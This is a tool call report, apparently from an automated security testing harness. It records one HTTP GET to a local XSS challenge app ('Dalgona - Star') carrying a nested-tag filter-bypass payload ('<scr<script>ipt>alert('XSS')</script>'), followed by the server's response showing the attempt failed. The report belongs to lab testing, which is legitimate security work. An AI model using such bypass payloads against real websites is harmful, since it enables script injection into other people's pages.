# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: test_nested_script_bypass
- **Call ID**: 3KY4X9hnmge3CPCl8GPhiYh48DT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<scr<script>ipt>alert('XSS')</script>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32798/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32798/page)
[info] request packet (239 bytes):
GET /page?name=%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32798 is open
[info] dns: 84ns, connect: 733.607µs, server: 182.863572ms, total: 185.226768ms
[info] response: HTTP/1.0 200 OK (body size: 924)
[info] request packet [size:239] saved to /home/djx/yakit-projects/temp/http-request-3478251199.txt
[info] response packet [size:1079] saved to /home/djx/yakit-projects/temp/http-response-1581969324.txt
[info] response packet (1079 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 12:20:05 GMT
Content-Length: 924


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    ipt>alert('XSS')
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
